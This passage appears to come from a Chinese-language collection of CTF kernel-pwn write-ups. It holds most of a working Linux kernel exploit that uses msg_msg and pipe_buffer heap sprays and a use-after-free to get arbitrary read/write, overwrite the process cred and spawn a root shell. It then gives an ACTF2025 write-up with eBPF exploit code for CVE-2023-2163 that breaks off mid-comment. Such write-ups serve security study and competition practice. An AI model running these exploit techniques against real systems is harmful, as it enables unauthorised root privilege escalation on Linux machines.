    ((struct Msgbuf*)msgp)->mtype = msgtyp;
    return msgsnd(msqid, msgp, msgsz, 0);
}

int peek_msg(int msqid, void *msgp, size_t msgsz, long msgtyp){
    return msgrcv(msqid, msgp, msgsz, msgtyp, IPC_NOWAIT | MSG_COPY | MSG_NOERROR);
}

void build_msg(struct msg_msg *msg, uint64_t m_list_next, uint64_t m_list_prev, 
              uint64_t m_type, uint64_t m_ts,  uint64_t next, uint64_t security)
{
    msg->m_list.next = m_list_next;
    msg->m_list.prev = m_list_prev;
    msg->m_type = m_type;
    msg->m_ts = m_ts;
    msg->next = next;
    msg->security = security;
}


/*
    pipe_buffer define
*/

#define PIPE_BUFFER_OPS_OFFSET 0x141f9c8
struct page;
struct pipe_buf_operations;
struct pipe_buffer {
	struct page *page;
	unsigned int offset, len;
	const struct pipe_buf_operations *ops;
	unsigned int flags;
	unsigned long private;
};

size_t *comm_addr;

/*
    读写原语 
*/
struct pipe_buffer * fake_pipe_buf;
const struct pipe_buf_operations *pipe_ops ;
unsigned int pipe_flags ;
unsigned long pipe_private;
arbitrary_read_by_pipe(size_t page_addr, size_t * buf, size_t size , int atk_msqid, size_t *msg_buf, size_t msgsz, size_t msgtyp){
    if(read_msg(atk_msqid,msg_buf, msgsz, msgtyp) < 0){
        log_error("faile to release atk msg_msg");
    }

    fake_pipe_buf = (struct pipe_buffer *)&msg_buf[511];//fake_pipe_buf 为 msg_buf[511] 的地址
    fake_pipe_buf->page = (struct page*)page_addr;
    fake_pipe_buf->offset = 0;
    fake_pipe_buf->len = 0xff8;                     //这个固定为 0xff8
    fake_pipe_buf->ops = pipe_ops;
    fake_pipe_buf->flags = pipe_flags;
    fake_pipe_buf->private = pipe_private;

    memset(msg_buf, 0, sizeof(msg_buf));

    if(write_msg(atk_msqid, msg_buf, msgsz, msgtyp)< 0){
        log_error("faile to alloc atk msg_msg");
    }

    if(read(atk_pipe[0], buf, 0xff0)<0){
        log_error("faile to read form pipe_buffer");
    }
    
}

arbitrary_write_by_pipe(size_t page_addr, size_t * buf, size_t size , int atk_msqid, size_t *msg_buf, size_t msgsz, size_t msgtyp){
    fake_pipe_buf = (struct pipe_buffer *)&msg_buf[516];
    if(read_msg(atk_msqid,msg_buf, msgsz, msgtyp) < 0){
        log_error("faile to release atk msg_msg");
    }

    fake_pipe_buf->page = (struct page*)page_addr;
    fake_pipe_buf->offset = 0;
    fake_pipe_buf->len = 0;
    fake_pipe_buf->ops = pipe_ops;

    if(write_msg(atk_msqid, msg_buf, msgsz, msgtyp)< 0){
        log_error("faile to alloc atk msg_msg");
    }

    size = size > 0xffe ? 0xffe : size;

    if(write(atk_pipe[1], buf, 0xff0)<0){
        log_error("faile to read form pipe_buffer");
    }
    
}

/*
    cred 
*/

struct cred {
    long usage;
    uint32_t uid;
    uint32_t gid;
    uint32_t suid;
    uint32_t sgid;
    uint32_t euid;
    uint32_t egid;
    uint32_t fsuid;
    uint32_t fsgid;
};

uint64_t cred_kaddr, cred_kpage_addr;
struct cred *cred_data;
char cred_data_buf[0x1000];
size_t page_offset_base = 0xffff888000000000;
//heap list :0xffffffffc0002050


void get_root_shell(void)
{
    if(getuid()) {
        log_error("[x] Failed to get the root!");
        sleep(5);
    }

    log_success("[+] Successful to get the root.");
    log_info("[*] Execve root shell now...");

    system("/bin/sh");

    /* to exit the process normally, instead of potential segmentation fault */
}



int main(){


    log_info("prepare enviroment");

    /*
        prepare enviroment : greater than the maximum file descriptor number that can be opened by this process
    */
    struct rlimit rl;

    rl.rlim_cur = 4096;
    rl.rlim_max = 4096;
    if(setrlimit(RLIMIT_NOFILE, &rl)<0){
        log_error("setrlimit failed!\n");
    }

    /*
        init to msgqid
    */

    bind_core(0);

    debug("init");

    fd = open("/proc/d3kheap2",2);
    if(fd < 0){
        log_error("open fd failed");
    }
    for(int i=0; i<MAX_MSQID; i++){
        reclaim_msqid[i] =  get_msg_queue();
        if(reclaim_msqid[i] < 0){
            log_error("get msg_msg failed");
        }
    }
    for(int i=0; i<MAX_MSQID; i++){
        vuln_msqid[i] =  get_msg_queue();
        if(vuln_msqid[i] < 0){
            log_error("get msg_msg failed");
        }
    }
    for(int i=0; i<MAX_MSQID; i++){
        evil_msqid[i] =  get_msg_queue();
        if(evil_msqid[i] < 0){
            log_error("get msg_msg failed");
        }
    }

    atk_msqid = get_msg_queue();
        if(atk_msqid < 0){
            log_error("get msg_msg failed");
        }   

    /*
        连续申请 msg_msg 让 slub 向高阶 order 请求连续的页面
    */

    log_info("[*] Preparing msg_msg for 4k page");
    for(int i = 0; i < MAX_MSQID; i++){
        for(int j=0; j < MSG_SPRAY_NR ; j++){
        if(write_msg(reclaim_msqid[i],msg_buf, 0x1000-MSG_HEAD_SIZE, MSG_TYPE_BASE+j) < 0 ){ //0xffff91ab02a30c00
            printf(ERROR_MSG("failed to set msg_msg")"%d\n" ,i);
        }
        }

    }

    log_info("[*] Preparing pipe_buffer...");

    for (int i = 0; i < PIPE_SPRAY_NR; i++) {
        if (pipe(pipe_fd[i]) < 0) {
            log_error("FAILED to prepare pipe_buffer!");
        }
    }


    /*
        spray moudle heap 
    */

    log_info("[*] Spray for d3kheap buffer");
    for(int i = 0; i < OBJS_NUM; i++){
        kalloc(i);
    }
    
    debug("check free");

    /*
    因为题目申请的 object 的大小为 0x800, 也就是 2k， 所以这里用 i/KMALLOC_2K_OBJ_PER_SLUB 就是要 free
    掉一个 slab 的，让这个 slab 被释放掉，从而能被 msg_msg 获取 
    */

    for(int i = 0; i < OBJS_NUM; i++){
        if(((i/KMALLOC_2K_OBJ_PER_SLUB) % 2) == 0){
            continue;
        }
        if(kfree(i)<0){
            printf(
                ERROR_MSG("FAILED to free no.")"%d",
                i
            );
        }
    }

    for(int i = 0; i < MAX_MSQID; i++){
        
        for(int j=0; j < (MSG_SPRAY_NR / 2); j++){
            if(read_msg(reclaim_msqid[i],msg_buf,0x1000-MSG_HEAD_SIZE,MSG_TYPE_BASE+j)<0){
                printf(ERROR_MSG("failed to reclaim msg_msg for 4k no.")"%d", i);
            }
            memset(msg_buf,0,0x1000);
            msg_buf[520]=i;
            msg_buf[521]=j;
            
            if(write_msg(vuln_msqid[i],msg_buf, MSGSEG_SIZE, MSG_TYPE_BASE + j) < 0 ){ //0xffff91ab02a30c00
                printf(ERROR_MSG("failed to set msg_msg")"%d\n" ,i);
            }
        }

    }

    for(int i = 0; i < OBJS_NUM; i++){
        if(((i/KMALLOC_2K_OBJ_PER_SLUB) % 2) != 0){
            continue;
        }
        if(kfree(i)<0){
            printf(
                ERROR_MSG("FAILED to free no.")"%d",
                i
            );
        }
    }


    for(int i = 0; i < MAX_MSQID; i++){
        for(int j=(MSG_SPRAY_NR / 2); j < MSG_SPRAY_NR; j++){
            if(read_msg(reclaim_msqid[i],msg_buf,0x1000-MSG_HEAD_SIZE,MSG_TYPE_BASE+j)<0){
                printf(ERROR_MSG("failed to reclaim msg_msg for 4k no.")"%d", i);
            }
            memset(msg_buf,0,0x1000);
            msg_buf[520]=i;
            msg_buf[521]=j;
            msg_buf[522] = 0x12451400+i;
            if(write_msg(vuln_msqid[i],msg_buf, MSGSEG_SIZE, MSG_TYPE_BASE + j) < 0 ){ //0xffff91ab02a30c00
                printf(ERROR_MSG("failed to set msg_msg")"%d\n" ,i);
            }
        }

    }





    log_info("[*] create UAF for msg_msg");

    for(int i = 0; i < OBJS_NUM; i++){
        if(kfree(i)<0){
            printf(
                ERROR_MSG("FAILED to free no.")"%d",
                i
            );
        }        
    }

    for(int i = 0; i < MAX_MSQID; i++){
        for(int j=0; j < MSG_SPRAY_NR; j++){
            msg_buf[520] = *(size_t *)"a1tea1te";
            msg_buf[520] += i;
            msg_buf[521] = *(size_t *)"d3ctfpwn";
            msg_buf[521] += j;

            msg_buf[522] = 0x11451400+i;
            // printf("msg_bug [520]:0x%llx\n", msg_buf[520]);
            // printf("msg_bug [521]:0x%llx\n", msg_buf[521]);
            if(write_msg(evil_msqid[i],msg_buf, MSGSEG_SIZE, MSG_TYPE_BASE + j) < 0 ){ //0xffff91ab02a30c00
                printf(ERROR_MSG("failed to set msg_msg")"%d\n" ,i);
                debug("faile");
            }
        }
    }

    log_info("");

    int evilqid_index ;
    int evilmsg_index ;
    int vulnqid_index ;
    int vulnmsg_index ;
    debug("check peek_msg");
    for(int i = 0; i < MAX_MSQID; i++){
        for(int j=0; j < MSG_SPRAY_NR; j++){
            //这里 msgtyp 是 j 是因为当参数为 MSG_COPY 时，要读取 no.msgtyp 的数据，此时 msgtyp 相当于 index
            if(peek_msg(vuln_msqid[i],msg_buf, MSGSEG_SIZE, j) < 0 ){ //0xffff91ab02a30c00
                printf(ERROR_MSG("failed to read msg_msg")"%d\n" ,i);
                debug("faile msg_msg");
            }
            
            if(msg_buf[520] ==  *(size_t *)"a1tea1te" || msg_buf[521] ==  *(size_t *)"d3ctfpwn"){
                printf("msg_buf[520]: 0x%llx\n",msg_buf[520]);
                printf("msg_buf[521]: 0x%llx\n",msg_buf[521]);
                evilqid_index = msg_buf[520] - *(size_t *)"a1tea1te" ;
                evilmsg_index = msg_buf[521] - *(size_t *)"d3ctfpwn" ;
                vulnqid_index = i;
                vulnmsg_index = j;
                printf(
                    SUCCESS_MSG("evilqid_index :")"%d\n"
                    SUCCESS_MSG("evilmsg_index :")"%d\n"
                    SUCCESS_MSG("vulnqid_index :")"%d\n"
                    SUCCESS_MSG("vulnmsg_index :")"%d\n",
                    evilqid_index,
                    evilmsg_index,
                    vulnqid_index,
                    vulnmsg_index
                );
                goto out_uaf_msg;
                debug("read msg_msg");
            }
        }
    }


out_uaf_msg:

    /*
        release vuln msg
    */
    debug("test");
    if(read_msg(vuln_msqid[vulnqid_index],msg_buf,MSGSEG_SIZE,MSG_TYPE_BASE+vulnmsg_index) < 0){
        log_error("faile to release vuln msg");
    }   //0xffff8880056e2800

    /*
        reclaim freed vuln msg to pipe_buffer
    */
    for(int i = 0; i < (PIPE_SPRAY_NR/2); i++){
        if(fcntl(pipe_fd[i][1],F_SETPIPE_SZ, 0x1000 * 32) < 0){
            log_error("faile to resize pipe_buffer");
        }
    }


    if(read_msg(evil_msqid[evilqid_index],msg_buf,MSGSEG_SIZE,MSG_TYPE_BASE+evilmsg_index) < 0){
        log_error("faile to release evil msg");
    }

    for(int i = 0; i < (PIPE_SPRAY_NR/2); i++){
        for(int j = 0; j < 8 ; j++){
            write(pipe_fd[i][1], &i, sizeof(i));
        }
    }

    //当执行完下面的循环，两个 pipe 同时占据 之前的 msg_msg 
    int victim_pipe;
    int overl_pipe;
    for(int i = (PIPE_SPRAY_NR/2); i < PIPE_SPRAY_NR; i++){
        if(fcntl(pipe_fd[i][1],F_SETPIPE_SZ, 0x1000 * 32) < 0){
            log_error("faile to resize pipe_buffer");
        }

        for (int j = 0; j < 114; j++) {
            write(pipe_fd[i][1], &i, sizeof(i));
        }

        for(int j = 0 ; j < (PIPE_SPRAY_NR / 2); j++){
            int ident;
            read(pipe_fd[j][0],&ident,sizeof(ident));
            if(ident != j){
                printf(SUCCESS_MSG("found victim pipe")"%d"
                       SUCCESS_MSG(" overlap with ")"%d \n",
                       j,
                       ident
                    );
                victim_pipe = j;
                overl_pipe = ident;
                goto out_overlap_pipe;
            }
            write(pipe_fd[j][1], &ident, sizeof(ident));
        }

    }


out_overlap_pipe:
    // release tht victim pipe
    debug("release victim pipe");
    close(pipe_fd[victim_pipe][0]);
    close(pipe_fd[victim_pipe][1]);


    
    if(pipe(atk_pipe) < 0 || fcntl(atk_pipe[1], F_SETPIPE_SZ, 0x1000*32) < 0){
        log_error("failed to alloced victim pipe");
    }

    //为了防止 msg_msg 的重新申请影响 pipe_buffer 的布局，所以我们使用 pipe_buffer[1], 将 pipe_buffer[0] 释放掉
    write(atk_pipe[1], "a1teapwn", 8);
    read(atk_pipe[0], msg_buf, 8);
    write(atk_pipe[1], "a1teapwn", 8);


    close(pipe_fd[overl_pipe][0]);
    close(pipe_fd[overl_pipe][1]);
    memset(msg_buf, 0, sizeof(msg_buf));

    
    if(write_msg(atk_msqid,msg_buf, MSGSEG_SIZE, MSG_TYPE_BASE) < 0){
        log_error("faile to alloc atk msg_msg");
    }

    write(atk_pipe[1], "a1teapwn", 8);

    if(read_msg(atk_msqid,msg_buf, MSGSEG_SIZE, MSG_TYPE_BASE) < 0){
        log_error("faile to alloc atk msg_msg");
    }

    struct pipe_buffer *leak_pipe_buf;

    leak_pipe_buf = (void *)&msg_buf[516];

    printf(SUCCESS_MSG("leak_pipe_buf->page: ")"0x%llx\n"
           SUCCESS_MSG("leak_pipe_buf->ops: ")"0x%llx\n",
           leak_pipe_buf->page,
           leak_pipe_buf->ops
    );
    pipe_flags = leak_pipe_buf->flags;
    pipe_private = leak_pipe_buf->private;
    pipe_ops = leak_pipe_buf->ops;
    vmemmap_base = (size_t)leak_pipe_buf->page & KASLR_MASK;

    printf(SUCCESS_MSG("kernel_base ")"0x%llx\n"
           SUCCESS_MSG("vmemmap_base: ")"0x%llx\n",
           kernel_base,
           vmemmap_base
    );

    if(write_msg(atk_msqid,msg_buf, MSGSEG_SIZE, MSG_TYPE_BASE) < 0){
        log_error("faile to alloc atk msg_msg");
    }

    /*
        page 属于一全局变量 mem_map ，里面是一个大的 page 结构体数组，每个 page 对应从 direct mapping area (0xffff888000000000) 开始的每一页，
        也就是 0xffff888000000000 + 0x1000 * page_index 
        https://www.interruptlabs.co.uk/articles/pipe-buffer
    */
    debug("arbitrary read by pipe");

    arbitrary_read_by_pipe(
        vmemmap_base + 0x9d000 / 0x1000 * 0x40,
        buf,
        0xff0,
        atk_msqid,
        msg_buf,
        MSGSEG_SIZE,
        MSG_TYPE_BASE
     );
    

    size_t kernel_leak = buf[0];
    for (int loop_nr = 0; 1; loop_nr++) {
        if (kernel_leak > 0xffffffff81000000
            && (kernel_leak & 0xff) < 0x100) {
            kernel_base = kernel_leak & 0xfffffffffffff000;
            if (loop_nr != 0) {
                puts("");
            }
            printf(
                INFO_MSG("[*] Leak secondary_startup_64 : ") "%lx\n",kernel_leak
            );
            printf(SUCCESS_MSG("[+] Got kernel base: ") "%lx\n", kernel_base);
            printf(SUCCESS_MSG("[+] Got vmemmap_base: ") "%lx\n", vmemmap_base);
            break;
        } else {
            printf("[?] Got leak: %lx\n", kernel_leak);
            sleep(2);
        }

        for (int i = 0; i < 80; i++) {
            putchar('\b');
        }
        printf(
            "[No.%d loop] Got unmatched data: %lx, keep looping...",
            loop_nr,
            kernel_leak
        );

        vmemmap_base -= KASLR_GRANULARITY;
        arbitrary_read_by_pipe(
            vmemmap_base + 0x9d000 / 0x1000 * 0x40,
            buf,
            0xff0,
            atk_msqid,
            msg_buf,
            MSGSEG_SIZE,
            MSG_TYPE_BASE
        );
    }

    
    log_info("[*] Seeking task_struct in kernel space...");

    prctl(PR_SET_NAME, "a1tepwnpwnnn");
    uid = getuid();
    gid = getgid();

    for(int i =0; 1 ; i++){
        arbitrary_read_by_pipe(
            vmemmap_base + i * 0x40,
            buf,
            0xff0,
            atk_msqid,
            msg_buf,
            MSGSEG_SIZE,
            MSG_TYPE_BASE
        );
        comm_addr = memmem(buf, 0xff0, "a1tepwnpwnnn", 12);
        if (comm_addr && (comm_addr[-2] > 0xffff888000000000) /* task->cred */
            && (comm_addr[-3] > 0xffff888000000000) /* task->real_cred */
            && (comm_addr[-2] == comm_addr[-3])) {  /* should be equal */

            printf(
                SUCCESS_MSG("[+] Found task_struct on page: ") "%lx\n",
                (vmemmap_base + i * 0x40)
            );
            printf(SUCCESS_MSG("[+] Got cred address: ") "%lx\n",comm_addr[-2]);

            cred_kaddr = comm_addr[-2];
            cred_data = (void*) (cred_data_buf + (cred_kaddr & (0x1000 - 1)));
            page_offset_base = cred_kaddr & KASLR_MASK;

            while (1) {
                cred_kpage_addr = vmemmap_base + \
                                (cred_kaddr - page_offset_base) / 0x1000 * 0x40;
            
                arbitrary_read_by_pipe(
                    cred_kpage_addr,
                    cred_data_buf,
                    0xff0,
                    atk_msqid,
                    msg_buf,
                    MSGSEG_SIZE,
                    MSG_TYPE_BASE
                );
                if (cred_data->uid == uid
                    && cred_data->gid == gid) {
                    printf(
                        SUCCESS_MSG("[+] Got page_offset_base: ") "%lx\n",
                        page_offset_base
                    );
                    printf(
                        SUCCESS_MSG("[+] Found cred on page: ") "%lx\n",
                        cred_kpage_addr
                    );
                    break;
                }

                page_offset_base -= KASLR_GRANULARITY;
                puts("[?] Looping!?");
            }

            break;
        }
    }

    puts("[*] Overwriting cred and granting root privilege...");
    cred_data->uid = 0;
    cred_data->gid = 0;
    arbitrary_write_by_pipe(
        cred_kpage_addr,
        cred_data_buf,
        0xff0,
        atk_msqid,
        msg_buf,
        MSGSEG_SIZE,
        MSG_TYPE_BASE
    );

    setresuid(0, 0, 0);
    setresgid(0, 0, 0);
    get_root_shell();
    system("/bin/sh");

    debug("final");


}

````









### ACTF2025- arandom

#### 题目分析：

载入模块时，会生成一个结构体 `AAA` ，并随机生成三个值， `AAA.rand_size` ，`AAA.rand_offset` ，`AAA.rand_value`



![image-20251121104559604](E:\PWN\assets\image-20251121104559604.png)



功能1：申请大小为 `AAA.rand_size` 的堆块，flag 为 `GFP_kernel`

![image-20251121104533068](E:\PWN\assets\image-20251121104533068.png)



功能2：释放该堆块

![image-20251121104838708](E:\PWN\assets\image-20251121104838708.png)





功能3：在 （buffer + rand_offset） 的位置上写入 `AAA.value` 

![image-20251121104929300](E:\PWN\assets\image-20251121104929300.png)





功能4：读取 `AAA` 结构体的值

![image-20251121105026193](E:\PWN\assets\image-20251121105026193.png)





功能5：如果 *(buffer + rand_offset) == AAA.rand_value && *(buffer + rand_offset + 0x10) = AAA.rand_offset && *(buffer + rand_offset + 0x18) = AAA.rand_size ,

则 *(buffer + rand_offset + 0x20) = &get_random_bytes 

![image-20251121105056815](E:\PWN\assets\image-20251121105056815.png)





#### 利用思路：

[A deep dive into CVE-2023-2163: How we found and fixed an eBPF Linux Kernel Vulnerability - Google Bug Hunters](https://bughunters.google.com/blog/6303226026131456/a-deep-dive-into-cve-2023-2163-how-we-found-and-fixed-an-ebpf-linux-kernel-vulnerability#exploitation)

[security-research/pocs/linux/kernelctf/CVE-2025-40364_lts_cos/docs/exploit.md at 724d93a311e336db1d48ae8dd41e9c370c81c5a5 · google/security-research](https://github.com/google/security-research/blob/724d93a311e336db1d48ae8dd41e9c370c81c5a5/pocs/linux/kernelctf/CVE-2025-40364_lts_cos/docs/exploit.md)



可以利用 CVE-2023-2163 ，来实现任意地址读写。



**原理：**

当 ebpf 的 map 被 bpf_map_freeze 设置为只读之后，map 里的值就会被认为为常量。如果此时可以用别的方法，将 map 里任一地址的值从 0 改为一个奇数，也就是 & 1 = 1，此时 ebpf 的 verify 认为是 0&1 = 0，但是实际上是 修改的值 &1 = 1，从而能实现 OOB (越界读写)







**利用方法：**

buffer 申请到的堆块释放掉，并申请相应大小的 map

然后利用 bpf_map_freeze 将该 map 设置为只读

使用功能 3，在 buffer + AAA.rand_offset 的位置上写上 AAA.value。如果此时  AAA.value 正好为奇数，那么就能触发 0 or 1 的差异，从而触发漏洞，概率差不多是 50％



#### EXP：

```c
#define _GNU_SOURCE
#include<stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include<stdint.h>
#include <sys/types.h>
#include <sys/ipc.h>
#include <sys/msg.h>
#include <sys/time.h>
#include <sys/resource.h>
#include <unistd.h>

#include <sched.h>
#include <sys/types.h>          /* See NOTES */
#include <sys/socket.h>

#include <linux/bpf.h>
#include <sys/syscall.h>
#include <unistd.h>
#include <errno.h>
#include <sys/prctl.h>
//#include<a1te.h>
int dev_fd;

#define SUCCESS_MSG(msg)    "\033[32m\033[1m" msg "\033[0m"
#define INFO_MSG(msg)       "\033[34m\033[1m" msg "\033[0m"
#define ERROR_MSG(msg)      "\033[31m\033[1m" msg "\033[0m"

#define log_success(msg)    puts(SUCCESS_MSG(msg))
#define log_info(msg)       puts(INFO_MSG(msg))
#define log_error(msg)      puts(ERROR_MSG(msg))


void debug(){
    puts("point");
    getchar();
}


#define PIPE_SPRAY_NUM 0x400
int pipe_fd[PIPE_SPRAY_NUM][2];
char buf[0x2000];

int ioctl_read(char * buf){
    return ioctl(dev_fd,0x1004,buf);
}

int ioctl_alloc(){
    return ioctl(dev_fd,0x1001,buf);
}

int ioctl_setvalue(){
    return ioctl(dev_fd,0x1003,buf);
}

int ioctl_free(){
    return ioctl(dev_fd,0x1002,buf);
}


void bind_core(int core)
{
    cpu_set_t cpu_set;

    CPU_ZERO(&cpu_set);
    CPU_SET(core, &cpu_set);
    sched_setaffinity(getpid(), sizeof(cpu_set), &cpu_set);

    printf("\033[34m\033[1m[*] Process binded to core \033[0m%d\n", core);
}



void binary_dump(char *desc, void *addr, int len) {
    uint64_t *buf64 = (uint64_t *) addr;
    uint8_t *buf8 = (uint8_t *) addr;
    if (desc != NULL) {
        printf("\033[33m[*] %s:\n\033[0m", desc);
    }
    for (int i = 0; i < len / 8; i += 4) {
        printf("  %04x", i * 8);
        for (int j = 0; j < 4; j++) {
            i + j < len / 8 ? printf(" 0x%016lx", buf64[i + j]) : printf("                   ");
        }
        printf("   ");
        for (int j = 0; j < 32 && j + i * 8 < len; j++) {
            printf("%c", isprint(buf8[i * 8 + j]) ? buf8[i * 8 + j] : '.');
        }
        puts("");
    }
}





static __always_inline int bpf(int cmd, union bpf_attr *attr)
{
    return syscall(__NR_bpf, cmd, attr, sizeof(*attr));
}

#define BPF_RAW_INSN(CODE, DST, SRC, OFF, IMM) \
	((struct bpf_insn){                        \
		.code = CODE,                          \
		.dst_reg = DST,                        \
		.src_reg = SRC,                        \
		.off = OFF,                            \
		.imm = IMM})

#define BPF_LD_IMM64_RAW(DST, SRC, IMM)    \
	((struct bpf_insn){                    \
		.code = BPF_LD | BPF_DW | BPF_IMM, \
		.dst_reg = DST,                    \
		.src_reg = SRC,                    \
		.off = 0,                          \
		.imm = (__u32)(IMM)}),             \
		((struct bpf_insn){                \
			.code = 0,                     \
			.dst_reg = 0,                  \
			.src_reg = 0,                  \
			.off = 0,                      \
			.imm = ((__u64)(IMM)) >> 32})

#define BPF_MOV64_IMM(DST, IMM) BPF_RAW_INSN(BPF_ALU64 | BPF_MOV | BPF_K, DST, 0, 0, IMM)

#define BPF_MOV_REG(DST, SRC) BPF_RAW_INSN(BPF_ALU | BPF_MOV | BPF_X, DST, SRC, 0, 0)

#define BPF_MOV64_REG(DST, SRC) BPF_RAW_INSN(BPF_ALU64 | BPF_MOV | BPF_X, DST, SRC, 0, 0)

#define BPF_MOV_IMM(DST, IMM) BPF_RAW_INSN(BPF_ALU | BPF_MOV | BPF_K, DST, 0, 0, IMM)

#define BPF_RSH_REG(DST, SRC) BPF_RAW_INSN(BPF_ALU64 | BPF_RSH | BPF_X, DST, SRC, 0, 0)

#define BPF_LSH_IMM(DST, IMM) BPF_RAW_INSN(BPF_ALU64 | BPF_LSH | BPF_K, DST, 0, 0, IMM)

#define BPF_ALU64_IMM(OP, DST, IMM) BPF_RAW_INSN(BPF_ALU64 | BPF_OP(OP) | BPF_K, DST, 0, 0, IMM)

#define BPF_ALU64_REG(OP, DST, SRC) BPF_RAW_INSN(BPF_ALU64 | BPF_OP(OP) | BPF_X, DST, SRC, 0, 0)

#define BPF_ALU_IMM(OP, DST, IMM) BPF_RAW_INSN(BPF_ALU | BPF_OP(OP) | BPF_K, DST, 0, 0, IMM)

#define BPF_JMP_IMM(OP, DST, IMM, OFF) BPF_RAW_INSN(BPF_JMP | BPF_OP(OP) | BPF_K, DST, 0, OFF, IMM)

#define BPF_JMP_REG(OP, DST, SRC, OFF) BPF_RAW_INSN(BPF_JMP | BPF_OP(OP) | BPF_X, DST, SRC, OFF, 0)

#define BPF_JMP32_REG(OP, DST, SRC, OFF) BPF_RAW_INSN(BPF_JMP32 | BPF_OP(OP) | BPF_X, DST, SRC, OFF, 0)

#define BPF_JMP32_IMM(OP, DST, IMM, OFF) BPF_RAW_INSN(BPF_JMP32 | BPF_OP(OP) | BPF_K, DST, 0, OFF, IMM)

#define BPF_EXIT_INSN() BPF_RAW_INSN(BPF_JMP | BPF_EXIT, 0, 0, 0, 0)

#define BPF_LD_MAP_FD(DST, MAP_FD) BPF_LD_IMM64_RAW(DST, BPF_PSEUDO_MAP_FD, MAP_FD)

#define BPF_LD_IMM64(DST, IMM) BPF_LD_IMM64_RAW(DST, 0, IMM)

#define BPF_ST_MEM(SIZE, DST, OFF, IMM) BPF_RAW_INSN(BPF_ST | BPF_SIZE(SIZE) | BPF_MEM, DST, 0, OFF, IMM)

#define BPF_LDX_MEM(SIZE, DST, SRC, OFF) BPF_RAW_INSN(BPF_LDX | BPF_SIZE(SIZE) | BPF_MEM, DST, SRC, OFF, 0)

#define BPF_STX_MEM(SIZE, DST, SRC, OFF) BPF_RAW_INSN(BPF_STX | BPF_SIZE(SIZE) | BPF_MEM, DST, SRC, OFF, 0)

#define LOG_BUF_SIZE 65536


#define BPF_MAP_GET_ADDR(idx, dst)                                   \
    BPF_MOV64_REG(BPF_REG_1, BPF_REG_9),                             \ 
    BPF_MOV64_REG(BPF_REG_2, BPF_REG_10),                            \
    BPF_ALU64_IMM(BPF_ADD, BPF_REG_2, -4),                           \
    BPF_ST_MEM(BPF_W, BPF_REG_10, -4, idx),                          \
    BPF_RAW_INSN(BPF_JMP | BPF_CALL, 0, 0, 0,                        \  
                 BPF_FUNC_map_lookup_elem),                           \
    BPF_JMP_IMM(BPF_JNE, BPF_REG_0, 0, 1), BPF_EXIT_INSN(),          \ 
    BPF_MOV64_REG((dst), BPF_REG_0), BPF_MOV64_IMM(BPF_REG_0, 0)      \ 


char bpf_log_buf[LOG_BUF_SIZE];

#define ptr_to_u64(ptr) ((__u64)(unsigned long)(ptr))

int bpf_prog_load(enum bpf_prog_type type,
				  const struct bpf_insn *insns, int insn_cnt,
				  const char *license)
{
	union bpf_attr attr = {
		.prog_type = type,
		.insns = ptr_to_u64(insns),
		.insn_cnt = insn_cnt,
		.license = ptr_to_u64(license),
		.log_buf = ptr_to_u64(bpf_log_buf),
		.log_size = LOG_BUF_SIZE,
		.log_level = 1,
	};

	return bpf(BPF_PROG_LOAD, &attr);
}

bpf_map_create(unsigned int map_type, unsigned int key_size, 
               unsigned int value_size, unsigned int max_entries, unsigned int map_flags)
{
    union bpf_attr attr = {
        .map_type = map_type,
        .key_size = key_size,
        .value_size = value_size,
        .max_entries = max_entries,
        .map_flags = map_flags
    };

    return bpf(BPF_MAP_CREATE, &attr);
}

bpf_map_freeze(unsigned int map_fd){
       union bpf_attr attr = {
        .map_fd = map_fd
    };
    return bpf(BPF_MAP_FREEZE, &attr);
}

bpf_map_lookup_elem(int map_fd, const void *key, void *value)
{
    union bpf_attr attr = {
        .map_fd = map_fd,
        .key = (uint64_t) key,
        .value = (uint64_t) value,
    };

    return bpf(BPF_MAP_LOOKUP_ELEM, &attr);
}

// dst = map_lookup_elem(r9,idx)
// BPF map address acquisition macro
#define BPF_MAP_GET_ADDR(idx, dst)                                   \
    BPF_MOV64_REG(BPF_REG_1, BPF_REG_9),                             \ 
    BPF_MOV64_REG(BPF_REG_2, BPF_REG_10),                            \
    BPF_ALU64_IMM(BPF_ADD, BPF_REG_2, -4),                           \
    BPF_ST_MEM(BPF_W, BPF_REG_10, -4, idx),                          \
    BPF_RAW_INSN(BPF_JMP | BPF_CALL, 0, 0, 0,                        \  
                 BPF_FUNC_map_lookup_elem),                           \
    BPF_JMP_IMM(BPF_JNE, BPF_REG_0, 0, 1), BPF_EXIT_INSN(),          \ 
    BPF_MOV64_REG((dst), BPF_REG_0), BPF_MOV64_IMM(BPF_REG_0, 0)      \ 



int map_fd[3];
int prog_fd;
int read_prog;
int write_prog;
/*
    当 map 利用 bpf_map_freeze 设置为只读之后，map 内的值会默认为常量，此时利用内核漏洞导致能修改 map 内的值为一个奇数，就能触发 &= 0x1 的漏洞
    然后就能执行 BPF_FUNC_skb_load_bytes_relative 触发溢出
    利用思路：当 map 内存在一个 value，且 value & 0x1 == 1 时, 将 value 赋值给某个寄存器，假设时 r4, 
              此时让 r4 &= 0x1, verifer 会认为 r4 == 0, 但是实际 r4 == 1, 这样就能实现 OOB (越界读写)

*/

/*
        调用函数会导致 r0-r5 被标记为可能修改，所以不能用未清理的寄存器进行赋值
*/
int create_stack_overflow_prog(int map_fd, int map_fd2, unsigned int random_offset) {

    /*
        map_fd[0] : 0xffff888005234000
        map_fd[1] : 0xffff8880050fc000
        map_fd[2] : 0xffff88800526f000

        rbp: 0xffffc900001fbc58

        movabs rdi, map_fd[0] 
        mov [rbp-4], 0
        mov rsi, rbp
        add rsi, -4

        call map_lookup_elem :
            add rdi, 0x100
            mov eax, [rsi]
            cmp rax, 1
            jae next

            imul rax, rax, 0x2b90
            add rax, rdi
            jmp next
            
        next:
        mov r14, rax
        mov rcx, [r14+random_offset]
        and rcx, 0x1
        mov [rsp-0x8], 0xCAFE
        mov [rsp-0x10], 0xBACA

        mov r14, map_fd[1]
        mov [rsp-0x18], r14

        // *(rbp - 0x20) = rbp - 8
        mov r8, rbp
        add r8, -8
        mov [rbp-0x20], r8
        
        //恢复原先的 rdi, rdi = skb
        mov rdi, r15

        // esi = 0 , rdx = rbp-0x40, rcx = rcx + 8, r8 = 1
        xor esi, esi
        mov rdx, rbp
        add rdx, -40
        add rcx, 8
        mov r8d, 1

        call skb_load_bytes_relative :
             ► 0xffffffff81e9ebbf <bpf_skb_load_bytes_relative+79>    call   0xffffffff821eefc0          <memcpy>
                dest: 0xffffc900001fbc30 —▸ 0xffffffff8220da48 (cpu_bit_bitmap+8) ◂— 1
                src: 0xffff88800526e04e ◂— 0
                n: 9

